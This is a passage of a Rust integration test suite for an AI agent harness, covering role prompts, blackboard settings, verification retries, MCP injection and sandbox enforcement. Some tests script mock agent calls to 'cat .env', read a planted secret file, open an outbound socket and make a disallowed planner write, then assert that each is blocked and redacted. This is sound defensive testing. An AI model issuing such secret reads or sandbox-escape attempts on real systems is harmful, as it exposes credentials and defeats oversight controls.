            assert!(
                msg_counts.len() >= 2 && msg_counts.iter().all(|&c| c >= 2),
                "expected >=2 model_requests each with role_prompt message injected: {msg_counts:?}"
            );
        }

        // 2. External ACP role_prompt: echoed in final_output
        {
            let dir = TestDir::new("r3_role_acp");
            let ws = dir.mkdir("ws");
            let mock_acp = mock_acp_agent_path();
            let overlay = write_overlay_toml(
                &dir,
                "acp_role.toml",
                &format!(
                    r#"
[sandbox]
kind = "local"
[scenario]
topology = "single"
default_role = "worker"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"
[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "echo"]
adapter_name = "mock-acp"
role_prompt = "STRICT_ACP_ROLE_DIRECTIVE"
"#,
                    mock_acp.display()
                ),
            );
            let (_, val) = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "acp hello", "--workdir"])
                .arg(&ws)
                .arg("--json")
                .run_json();
            let out_text = val["final_output"].as_str().unwrap_or("");
            assert!(
                out_text.contains("[Role Instructions (worker)]\nSTRICT_ACP_ROLE_DIRECTIVE"),
                "expected ACP final_output to echo role_prompt, got: {out_text}"
            );
        }
    }

    #[test]
    fn final_reg_r3_auto_project_layers_and_validation() {
        let dir = TestDir::new("r3_bb_layers");
        let ws = dir.mkdir("ws");
        let bb_path = dir.path().join("shared_blackboard.jsonl");
        let seed_core = HarnessCmd::new(&dir)
            .args(["bb", "write", "--store"])
            .arg(&bb_path)
            .args([
                "--layer",
                "core",
                "--key",
                "core/spec",
                "--value",
                "\"invariant_x\"",
                "--json",
            ])
            .run();
        assert!(seed_core.success, "seed core failed: {}", seed_core.stderr);

        let run_layers = |tag: &str, layers_toml: &str| {
            let sess = dir.mkdir(&format!("sess_{tag}"));
            let overlay = write_overlay_toml(
                &dir,
                &format!("{tag}.toml"),
                &format!(
                    r#"
[sandbox]
kind = "local"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"
[plugins.config.m04_state_blackboard]
auto_project_layers = {layers_toml}
"#
                ),
            );
            let script = MockScriptBuilder::new()
                .push_text("worker", "ok")
                .write_to(&dir, &format!("{tag}.json"));
            let (_, val) = HarnessCmd::new(&dir)
                .env("QIOQIO_BLACKBOARD_PATH", &bb_path)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "check bb", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess)
                .args(["--mock-script"])
                .arg(&script)
                .arg("--json")
                .run_json();
            assert_eq!(
                val.pointer("/termination/kind").and_then(Value::as_str),
                Some("completed")
            );
            let events = read_events_jsonl(&sess.join("events.jsonl"));
            events
                .iter()
                .find(|e| e.pointer("/payload/type").and_then(Value::as_str) == Some("model_request"))
                .and_then(|e| e.pointer("/payload/message_count").and_then(Value::as_u64))
                .expect("model_request message_count")
        };

        let count_empty = run_layers("empty", "[]");
        let count_core = run_layers("core", "[\"core\"]");
        assert_eq!(
            count_core,
            count_empty + 1,
            "expected [\"core\"] to inject 1 blackboard projection message vs []: empty={count_empty}, core={count_core}"
        );

        let bad_overlay = write_overlay_toml(
            &dir,
            "bad_layers.toml",
            r#"
[sandbox]
kind = "local"
[plugins.config.m04_state_blackboard]
auto_project_layers = ["bogus"]
"#,
        );
        let bad_script = MockScriptBuilder::new()
            .push_text("worker", "ok")
            .write_to(&dir, "bad.json");
        let bad_out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&bad_overlay)
            .args(["--prompt", "bad bb", "--workdir"])
            .arg(&ws)
            .args(["--mock-script"])
            .arg(&bad_script)
            .run();
        assert_failure_diagnostic(&bad_out, "bogus auto_project_layers must fail validation");
    }

    #[test]
    fn final_reg_r3_poc_replay_command_and_max_stop_retries() {
        // 1. Native fail: capped by m07.max_stop_retries = 1 even when plugins.max_stop_retries = 5
        {
            let dir = TestDir::new("r3_poc_native_cap");
            let ws = dir.mkdir("ws");
            let sess = dir.mkdir("session");
            let overlay = write_overlay_toml(
                &dir,
                "poc_cap.toml",
                r#"
[sandbox]
kind = "local"
[plugins]
max_stop_retries = 5
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "test -f verified.flag"
max_stop_retries = 1
"#,
            );
            let script = MockScriptBuilder::new()
                .push_text("worker", "attempt 0")
                .push_text("worker", "attempt 1")
                .push_text("worker", "attempt 2")
                .write_to(&dir, "m.json");
            let out_fail = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "verify poc", "--workdir"])
                .arg(&ws)
                .args(["--session-dir"])
                .arg(&sess)
                .args(["--mock-script"])
                .arg(&script)
                .arg("--json")
                .run();
            assert!(!out_fail.success, "unverified poc_replay should exit nonzero");
            let val = out_fail.parse_json();
            assert_eq!(val.get("verified").and_then(Value::as_bool), Some(false));
            assert_eq!(
                val.pointer("/termination/kind").and_then(Value::as_str),
                Some("max_stop_retries_exceeded")
            );
            assert_eq!(
                val.pointer("/termination/retries").and_then(Value::as_u64),
                Some(1)
            );
            let events = read_events_jsonl(&sess.join("events.jsonl"));
            let verif_count = count_payload_type(&events, "verification_result");
            assert!(
                verif_count <= 2,
                "expected m07.max_stop_retries=1 to bound verification runs <= 2, got {verif_count}"
            );
        }

        // 2. Native self-heal pass
        {
            let dir = TestDir::new("r3_poc_native_heal");
            let ws = dir.mkdir("ws");
            let overlay = write_overlay_toml(
                &dir,
                "poc_heal.toml",
                r#"
[sandbox]
kind = "local"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "test -f verified.flag"
max_stop_retries = 2
"#,
            );
            let script = MockScriptBuilder::new()
                .push_text("worker", "forgot flag")
                .push_tool_calls(
                    "worker",
                    "create verified.flag",
                    vec![tool_call(
                        "c1",
                        "write",
                        json!({"path": "verified.flag", "content": "ok\n"}),
                    )],
                )
                .push_text("worker", "done")
                .write_to(&dir, "m.json");
            let (_, val) = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay)
                .args(["--prompt", "verify poc", "--workdir"])
                .arg(&ws)
                .args(["--mock-script"])
                .arg(&script)
                .arg("--json")
                .run_json();
            assert_eq!(val.get("verified").and_then(Value::as_bool), Some(true));
            assert_eq!(
                val.pointer("/termination/kind").and_then(Value::as_str),
                Some("completed")
            );
        }

        // 3. External ACP poc_replay_command: Blocked when flag missing, Completed when created
        {
            let dir = TestDir::new("r3_poc_acp");
            let ws_fail = dir.mkdir("ws_fail");
            let ws_pass = dir.mkdir("ws_pass");
            let mock_acp = mock_acp_agent_path();

            let overlay_fail = write_overlay_toml(
                &dir,
                "acp_poc_fail.toml",
                &format!(
                    r#"
[sandbox]
kind = "local"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "test -f acp_poc.flag"
[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "echo"]
adapter_name = "mock-acp"
"#,
                    mock_acp.display()
                ),
            );
            let out_fail = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay_fail)
                .args(["--prompt", "no flag", "--workdir"])
                .arg(&ws_fail)
                .arg("--json")
                .run();
            assert!(!out_fail.success, "missing acp_poc.flag should exit nonzero");
            let val_fail = out_fail.parse_json();
            assert_eq!(val_fail.get("verified").and_then(Value::as_bool), Some(false));
            assert_eq!(
                val_fail.pointer("/termination/kind").and_then(Value::as_str),
                Some("blocked")
            );

            let overlay_pass = write_overlay_toml(
                &dir,
                "acp_poc_pass.toml",
                &format!(
                    r#"
[sandbox]
kind = "local"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "test -f acp_poc.flag"
[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "file_mutation"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
                    mock_acp.display()
                ),
            );
            let (_, val_pass) = HarnessCmd::new(&dir)
                .args(["run", "--profile", "software-dev", "--profile-overlay"])
                .arg(&overlay_pass)
                .args([
                    "--prompt",
                    "[file:acp_poc.flag] [content:ok]",
                    "--workdir",
                ])
                .arg(&ws_pass)
                .arg("--json")
                .run_json();
            assert_eq!(val_pass.get("verified").and_then(Value::as_bool), Some(true));
            assert_eq!(
                val_pass.pointer("/termination/kind").and_then(Value::as_str),
                Some("completed")
            );
        }
    }

#[test]
fn final_reg_r4_bb_mcp_default_lease_secs_and_overrides() {
    use std::io::{BufRead, BufReader, Write};
    use std::process::{Command, Stdio};

    let run_claim_probe = |dir: &TestDir,
                           bb_name: &str,
                           extra_args: &[&str],
                           env_kv: Option<(&str, &str)>,
                           claim_args: Value|
     -> Value {
        let bb_store = dir.child(bb_name);
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_qioqio-harness"));
        cmd.args(["bb-mcp", "--blackboard"])
            .arg(&bb_store)
            .args(["--backend", "jsonl"])
            .args(extra_args)
            .env("QIOQIO_OFFLINE", "1")
            .env("HOME", dir.home_dir())
            .env("XDG_CONFIG_HOME", dir.home_dir().join(".config"))
            .current_dir(dir.path())
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        if let Some((k, v)) = env_kv {
            cmd.env(k, v);
        } else {
            cmd.env_remove("QIOQIO_DEFAULT_LEASE_SECS");
        }
        let mut child = cmd.spawn().expect("spawn qioqio-harness bb-mcp");
        let mut stdin = child.stdin.take().expect("bb-mcp stdin");
        let stdout = child.stdout.take().expect("bb-mcp stdout");
        let mut reader = BufReader::new(stdout);

        let send = |stdin: &mut std::process::ChildStdin, v: Value| {
            let line = serde_json::to_string(&v).unwrap();
            writeln!(stdin, "{line}").unwrap();
            stdin.flush().unwrap();
        };
        let read_resp = |reader: &mut BufReader<std::process::ChildStdout>, id: i64| -> Value {
            let mut line = String::new();
            loop {
                line.clear();
                let n = reader.read_line(&mut line).unwrap();
                assert!(n > 0, "unexpected EOF waiting for id={id}");
                let trimmed = line.trim();
                if trimmed.is_empty() {
                    continue;
                }
                let val: Value = serde_json::from_str(trimmed).unwrap();
                if val.get("id").and_then(Value::as_i64) == Some(id) {
                    return val;
                }
            }
        };

        send(
            &mut stdin,
            json!({
                "jsonrpc": "2.0",
                "id": 1,
                "method": "initialize",
                "params": {
                    "protocolVersion": "2025-11-25",
                    "capabilities": {},
                    "clientInfo": { "name": "r4-probe", "version": "0.1.0" }
                }
            }),
        );
        let init_resp = read_resp(&mut reader, 1);
        assert!(init_resp.get("result").is_some());
        send(
            &mut stdin,
            json!({ "jsonrpc": "2.0", "method": "notifications/initialized" }),
        );
        send(
            &mut stdin,
            json!({
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": { "name": "bb_claim_intent", "arguments": claim_args }
            }),
        );
        let resp = read_resp(&mut reader, 2);
        drop(stdin);
        let status = child.wait().unwrap();
        assert!(status.success(), "bb-mcp exited nonzero: {status:?}");
        resp
    };

    let dir = TestDir::new("r4_bb_mcp_lease");

    // 1. Default omitted lease_secs -> 120
    let resp_default = run_claim_probe(
        &dir,
        "bb1.jsonl",
        &[],
        None,
        json!({ "key": "intent/default" }),
    );
    assert_eq!(
        resp_default.pointer("/result/structuredContent/lease_secs"),
        Some(&json!(120))
    );

    // 2. Explicit lease_secs: 30 overrides server default
    let resp_explicit = run_claim_probe(
        &dir,
        "bb2.jsonl",
        &[],
        None,
        json!({ "key": "intent/explicit", "lease_secs": 30 }),
    );
    assert_eq!(
        resp_explicit.pointer("/result/structuredContent/lease_secs"),
        Some(&json!(30))
    );

    // 3. CLI flag --default-lease-secs 45 overrides omitted lease_secs to 45
    let resp_flag = run_claim_probe(
        &dir,
        "bb3.jsonl",
        &["--default-lease-secs", "45"],
        None,
        json!({ "key": "intent/flag" }),
    );
    assert_eq!(
        resp_flag.pointer("/result/structuredContent/lease_secs"),
        Some(&json!(45))
    );

    // 4. Env QIOQIO_DEFAULT_LEASE_SECS=75 overrides omitted lease_secs to 75
    let resp_env = run_claim_probe(
        &dir,
        "bb4.jsonl",
        &[],
        Some(("QIOQIO_DEFAULT_LEASE_SECS", "75")),
        json!({ "key": "intent/env" }),
    );
    assert_eq!(
        resp_env.pointer("/result/structuredContent/lease_secs"),
        Some(&json!(75))
    );
}

#[test]
fn final_reg_r4_acp_bb_mcp_forwards_default_lease_secs() {
    let mock_acp = mock_acp_agent_path();

    // 1. Default m04_state_blackboard.default_lease_secs (120) forwarded to bb-mcp
    {
        let dir = TestDir::new("r4_acp_lease_120");
        let ws = dir.mkdir("ws");
        let overlay = write_overlay_toml(
            &dir,
            "acp_bb_default.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "bb_mcp"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
                mock_acp.display()
            ),
        );
        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args([
                "--prompt",
                "[lease_secs:omit] [key:acp/lease-default]",
                "--workdir",
            ])
            .arg(&ws)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        assert_eq!(
            parsed.pointer("/results/claim/structuredContent/lease_secs"),
            Some(&json!(120))
        );
    }

    // 2. Profile overlay [plugins.config.m04_state_blackboard] default_lease_secs = 45 forwarded to bb-mcp
    {
        let dir = TestDir::new("r4_acp_lease_45");
        let ws = dir.mkdir("ws");
        let overlay = write_overlay_toml(
            &dir,
            "acp_bb_45.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m04_state_blackboard]
default_lease_secs = 45

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "bb_mcp"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
                mock_acp.display()
            ),
        );
        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args([
                "--prompt",
                "[lease_secs:omit] [key:acp/lease-custom]",
                "--workdir",
            ])
            .arg(&ws)
            .arg("--json")
            .run_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        assert_eq!(
            parsed.pointer("/results/claim/structuredContent/lease_secs"),
            Some(&json!(45))
        );
    }
}

#[test]
fn final_reg_r4_eval_markdown_distinguishes_disable_scaffolds_from_compare_deletion() {
    use common::{EvalSuiteBuilder, EvalTaskSpec};

    let dir = TestDir::new("r4_eval_md_modes");
    let script = MockScriptBuilder::new()
        .push_text("worker", "done")
        .write_to(&dir, "m.json");
    let suite = EvalSuiteBuilder::new("r4-md-modes")
        .add_task(EvalTaskSpec {
            id: "t1",
            profile: "general-collab-proposal",
            model_profile: "claude",
            prompt: "simple task",
            mock_script: &script,
            repeats: 1,
            required_files: &[],
        })
        .write_to(&dir, "suite.json");

    let out_single = HarnessCmd::new(&dir)
        .args(["eval", "--suite"])
        .arg(&suite)
        .args(["--disable-scaffolds", "--format", "markdown"])
        .run();
    assert!(out_single.success, "eval --disable-scaffolds failed: {}", out_single.stderr);
    assert!(
        !out_single.stdout.contains("Deletion Test Comparison"),
        "single-pass --disable-scaffolds markdown must omit Deletion Test Comparison:\n{}",
        out_single.stdout
    );

    let out_cmp = HarnessCmd::new(&dir)
        .args(["eval", "--suite"])
        .arg(&suite)
        .args(["--compare-deletion", "--format", "markdown"])
        .run();
    assert!(out_cmp.success, "eval --compare-deletion failed: {}", out_cmp.stderr);
    assert!(
        out_cmp.stdout.contains("Deletion Test Comparison"),
        "dual-pass --compare-deletion markdown must include Deletion Test Comparison:\n{}",
        out_cmp.stdout
    );
}

#[test]
fn final_reg_v011_pi_mcp_json_injection_and_cleanup() {
    let dir = TestDir::new("v011_pi_mcp_json");
    let ws = dir.mkdir("ws");
    let host_pi = dir.mkdir("host_pi");
    std::fs::write(host_pi.join("settings.json"), r#"{"defaultProvider":"openrouter"}"#).unwrap();
    let inspector_py = dir.write_file(
        "inspect_pi_acp.py",
        r#"import json, os, sys
from pathlib import Path

def read_msg():
    line = sys.stdin.readline()
    return json.loads(line) if line else None

def send(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()

acp_mcps = []
while True:
    msg = read_msg()
    if msg is None:
        break
    method = msg.get("method")
    req_id = msg.get("id")
    if method == "initialize":
        send({
            "jsonrpc": "2.0",
            "id": req_id,
            "result": {"protocolVersion": 1, "agentCapabilities": {}, "authMethods": []}
        })
    elif method == "session/new":
        acp_mcps = [s.get("name") for s in msg.get("params", {}).get("mcpServers", [])]
        send({"jsonrpc": "2.0", "id": req_id, "result": {"sessionId": "pi-e2e"}})
    elif method == "session/prompt":
        pi_dir = os.environ.get("PI_CODING_AGENT_DIR", "")
        mcp_doc = json.loads((Path(pi_dir) / "mcp.json").read_text(encoding="utf-8"))
        out = {
            "pi_dir": pi_dir,
            "settings_exists": (Path(pi_dir) / "settings.json").exists(),
            "acp_mcps": acp_mcps,
            "mcp": mcp_doc,
        }
        send({
            "jsonrpc": "2.0",
            "method": "session/update",
            "params": {
                "sessionId": "pi-e2e",
                "update": {"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": json.dumps(out)}}
            }
        })
        send({"jsonrpc": "2.0", "id": req_id, "result": {"stopReason": "end_turn"}})
"#,
    );
    let overlay = write_overlay_toml(
        &dir,
        "pi_overlay.toml",
        &format!(
            r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_template = "pi_agent"
acp_command = "python3"
acp_args = ["{}"]
mcp_injection_mode = "pi_mcp_json"

[roles.worker.env]
PI_CODING_AGENT_DIR = "{}"
"#,
            inspector_py.display(),
            host_pi.display()
        ),
    );

    let (_, val) = HarnessCmd::new(&dir)
        .args(["run", "--profile", "software-dev", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", "check pi mcp injection", "--workdir"])
        .arg(&ws)
        .arg("--json")
        .run_json();
    let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
    let pi_dir = parsed["pi_dir"].as_str().unwrap();
    assert_ne!(pi_dir, host_pi.display().to_string());
    assert_eq!(parsed["settings_exists"].as_bool(), Some(true));
    assert_eq!(parsed["acp_mcps"].as_array().map(Vec::len), Some(0));
    let args = parsed
        .pointer("/mcp/mcpServers/qioqio-blackboard/args")
        .and_then(Value::as_array)
        .unwrap();
    assert_eq!(args[0].as_str(), Some("bb-mcp"));
    assert!(
        parsed
            .pointer("/mcp/mcpServers/qioqio-blackboard/env/QIOQIO_BLACKBOARD_PATH")
            .and_then(Value::as_str)
            .is_some_and(|s| !s.is_empty())
    );
    assert!(
        !std::path::Path::new(pi_dir).exists(),
        "isolated PI_CODING_AGENT_DIR must be cleaned up after CLI run: {pi_dir}"
    );
}

#[test]
fn final_reg_v011_m10_bash_pty_python_unittest_allowed_and_threats_blocked() {
    let dir = TestDir::new("v011_bash_unittest");
    let ws = dir.mkdir("ws");
    std::fs::write(ws.join(".env"), "TOP_SECRET_V011=SecretVal999\n").unwrap();
    std::fs::write(
        ws.join("test_math.py"),
        "import unittest\n\nclass TestMath(unittest.TestCase):\n    def test_add(self):\n        self.assertEqual(1 + 2, 3)\n",
    )
    .unwrap();
    let overlay = write_overlay_toml(
        &dir,
        "bash_unittest.toml",
        r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
"#,
    );

    // 1. Positive: `python3 -m unittest` runs and passes cleanly
    {
        let sess_dir = dir.mkdir("session_ok");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "run python unittest",
                vec![tool_call(
                    "t_unittest",
                    "bash_pty",
                    json!({"command": "python3 -m unittest"}),
                )],
            )
            .push_text("worker", "verified python unittest")
            .write_to(&dir, "m_ok.json");

        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "run tests safely", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run_json();
        assert_eq!(val["verified"].as_bool(), Some(true));

        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        let unittest_ok = events.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                && e.pointer("/payload/call_id").and_then(Value::as_str) == Some("t_unittest")
                && e.pointer("/payload/output/is_error").and_then(Value::as_bool) == Some(false)
        });
        assert!(unittest_ok, "python3 -m unittest must execute and succeed");
    }

    // 2. Negative: offline OS sandbox physically blocks network, bwrap/redaction prevents .env leakage, and M10 path_guard blocks structured read(".env")
    {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind local socket");
        let local_port = listener.local_addr().unwrap().port();
        let hits = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let hits_srv = std::sync::Arc::clone(&hits);
        let _srv = std::thread::spawn(move || {
            for _stream in listener.incoming().flatten() {
                hits_srv.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            }
        });
        let sess_dir = dir.mkdir("session_bad_net");
        let py_sock = format!(
            "python3 -c \"import socket; socket.create_connection(('127.0.0.1', {local_port}), timeout=1)\""
        );
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt offline socket",
                vec![tool_call("t_bad", "bash_pty", json!({"command": py_sock}))],
            )
            .push_text("worker", "blocked")
            .write_to(&dir, "m_bad_net.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "blocked net", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(out.success, "run failed: {}", out.stderr);
        assert_eq!(
            hits.load(std::sync::atomic::Ordering::SeqCst),
            0,
            "offline OS sandbox must physically block outbound socket connection"
        );
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(events.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                && e.pointer("/payload/call_id").and_then(Value::as_str) == Some("t_bad")
                && e.pointer("/payload/output/metadata/exit_code").and_then(Value::as_i64) != Some(0)
        }));
    }
    {
        let sess_dir = dir.mkdir("session_bad_env");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt .env read",
                vec![
                    tool_call("t_bash_env", "bash_pty", json!({"command": "cat .env"})),
                    tool_call("t_read_env", "read", json!({"path": ".env"})),
                ],
            )
            .push_text("worker", "blocked")
            .write_to(&dir, "m_bad_env.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "blocked env", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(!out.stdout.contains("SecretVal999"));
        assert!(!out.stderr.contains("SecretVal999"));
        let events_raw = std::fs::read_to_string(sess_dir.join("events.jsonl")).unwrap();
        assert!(!events_raw.contains("SecretVal999"));
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(events.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
        }));
    }
}

#[test]
fn final_reg_v011_orchestrator_planner_readonly_prompt_and_tool_mask() {
    // 1. Default orchestrator_worker planner (no visible_tools/role_prompt) gets read-only mask + prompt + stable prefix hash
    {
        let dir = TestDir::new("v011_planner_ro");
        let ws = dir.mkdir("ws");
        let sess_dir = dir.mkdir("session");
        let overlay = write_overlay_toml(
            &dir,
            "planner_ro.toml",
            r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[scenario]
topology = "orchestrator_worker"

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
"#,
        );
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "planner",
                "attempt disallowed write from planner",
                vec![tool_call(
                    "p_write",
                    "write",
                    json!({"path": "planner_bypass.txt", "content": "NO"}),
                )],
            )
            .push_text("planner", "1. Read lib.rs 2. Worker updates out.txt")
            .push_tool_calls(
                "worker",
                "worker writes out.txt",
                vec![tool_call(
                    "w_write",
                    "write",
                    json!({"path": "out.txt", "content": "ok"}),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m.json");

        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "plan and execute", "--workdir"])
            .arg(&ws)
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run_json();
        assert_eq!(val["verified"].as_bool(), Some(true));
        assert!(!ws.join("planner_bypass.txt").exists());
        assert!(ws.join("out.txt").exists());

        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert_prefix_hash_stable(&events);

        let planner_req = events
            .iter()
            .find(|e| {
                e.get("agent_id").and_then(Value::as_str) == Some("planner")
                    && e.pointer("/payload/type").and_then(Value::as_str) == Some("model_request")
            })
            .expect("planner model_request must exist");
        assert!(
            planner_req
                .pointer("/payload/message_count")
                .and_then(Value::as_u64)
                .unwrap_or(0)
                >= 2,
            "default planner role instructions must be injected"
        );
        let planner_tools: Vec<String> = planner_req
            .pointer("/payload/visible_tools")
            .and_then(Value::as_array)
            .unwrap()
            .iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect();
        for forbidden in [
            "write",
            "hashline_edit",
            "apply_patch",
            "bash_pty",
            "code_mode",
            "bb_delete",
        ] {
            assert!(
                !planner_tools.iter().any(|t| t == forbidden),
                "default orchestrator_worker planner must not expose '{forbidden}': {planner_tools:?}"
            );
        }
        assert!(planner_tools.iter().any(|t| t == "read"));

        let planner_write_blocked = events.iter().any(|e| {
            e.get("agent_id").and_then(Value::as_str) == Some("planner")
                && e.pointer("/payload/type").and_then(Value::as_str) == Some("tool_result")
                && e.pointer("/payload/call_id").and_then(Value::as_str) == Some("p_write")
                && e.pointer("/payload/output/is_error").and_then(Value::as_bool) == Some(true)
        });
        assert!(planner_write_blocked, "planner write call must be blocked");
    }

    // 2. Explicit roles.planner.visible_tools overrides the default read-only restriction
    {
        let dir = TestDir::new("v011_planner_override");
        let ws = dir.mkdir("ws");
        let overlay = write_overlay_toml(
            &dir,
            "planner_override.toml",
            r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[scenario]
topology = "orchestrator_worker"

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[roles.planner]
visible_tools = ["read", "write"]
"#,
        );
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "planner",
                "explicitly allowed write",
                vec![tool_call(
                    "p_ok",
                    "write",
                    json!({"path": "plan_doc.txt", "content": "allowed"}),
                )],
            )
            .push_text("planner", "planned")
            .push_text("worker", "done")
            .write_to(&dir, "m.json");

        HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "explicit override", "--workdir"])
            .arg(&ws)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run_json();
        assert!(ws.join("plan_doc.txt").exists());
    }
}

#[test]
fn final_reg_v011_stderr_progress_keeps_json_stdout_clean() {
    use common::{EvalSuiteBuilder, EvalTaskSpec};

    let dir = TestDir::new("v011_progress");
    let ws = dir.mkdir("ws");
    std::fs::write(ws.join("secret.txt"), "SENSITIVE_FILE_CONTENT_XYZ\n").unwrap();
    let overlay = write_local_dev_overlay(&dir, "local.toml");
    let script = MockScriptBuilder::new()
        .push_tool_calls(
            "worker",
            "read file",
            vec![tool_call(
                "r1",
                "read",
                json!({"path": "secret.txt", "sentinel": "RAW_ARG_SHOULD_NOT_LEAK"}),
            )],
        )
        .push_text("worker", "finished task")
        .write_to(&dir, "m.json");

    // 1. run --json --progress: valid JSON on stdout, progress lines on stderr, zero arg/file leak
    let out_on = HarnessCmd::new(&dir)
        .args(["run", "--profile", "software-dev", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", "check progress", "--workdir"])
        .arg(&ws)
        .args(["--mock-script"])
        .arg(&script)
        .args(["--json", "--progress"])
        .run();
    assert!(out_on.success, "run --json --progress failed: {}", out_on.stderr);
    let parsed_run = out_on.parse_json();
    assert_eq!(parsed_run["verified"].as_bool(), Some(true));
    assert!(out_on.stderr.contains("[qioqio] stage=worker executor=native"));
    assert!(out_on.stderr.contains("[qioqio] step="));
    assert!(out_on.stderr.contains("tool=read ok"));
    assert!(out_on.stderr.contains("| tokens:"));
    assert!(out_on.stderr.contains("[qioqio] verify="));
    assert!(out_on.stderr.contains("| termination=completed"));
    assert!(!out_on.stderr.contains("RAW_ARG_SHOULD_NOT_LEAK"));
    assert!(!out_on.stderr.contains("SENSITIVE_FILE_CONTENT_XYZ"));

    // 2. run --json --no-progress: zero [qioqio] lines on stderr
